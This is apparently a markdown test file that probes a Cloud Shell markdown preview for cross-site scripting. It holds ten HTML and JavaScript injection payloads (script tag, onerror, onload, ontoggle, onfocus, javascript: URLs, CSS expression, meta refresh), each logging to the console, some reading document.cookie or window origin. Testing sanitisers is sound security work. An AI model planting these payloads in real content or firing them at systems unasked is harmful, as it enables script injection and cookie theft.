# Cloud Shell MD Preview — Security Test

## Test 1: Basic JS execution
<script>console.log('[T1] script tag executed — origin: ' + window.origin + ' | domain: ' + document.domain)</script>

## Test 2: IMG onerror
<img src=x onerror="console.log('[T2] img onerror executed — origin: ' + window.origin)">

## Test 3: SVG inline
<svg onload="console.log('[T3] svg onload executed — cookie: ' + document.cookie)"></svg>

## Test 4: Details/summary
<details open ontoggle="console.log('[T4] ontoggle executed')"><summary>click</summary></details>

## Test 5: iframe
<iframe onload="console.log('[T5] iframe onload — src domain: ' + this.contentDocument)" src="about:blank"></iframe>

## Test 6: Input autofocus
<input autofocus onfocus="console.log('[T6] onfocus executed — parent: ' + window.parent.location)">

## Test 7: Link click
<a href="javascript:console.log('[T7] javascript: href executed')">click me</a>

## Test 8: CSS expression (IE legacy, may still work in some renderers)
<div style="width:expression(console.log('[T8] CSS expression executed'))">test</div>

## Test 9: Meta refresh
<meta http-equiv="refresh" content="99; url=javascript:console.log('[T9] meta refresh js executed')">

## Test 10: Object tag
<object data="javascript:console.log('[T10] object data js')"></object>
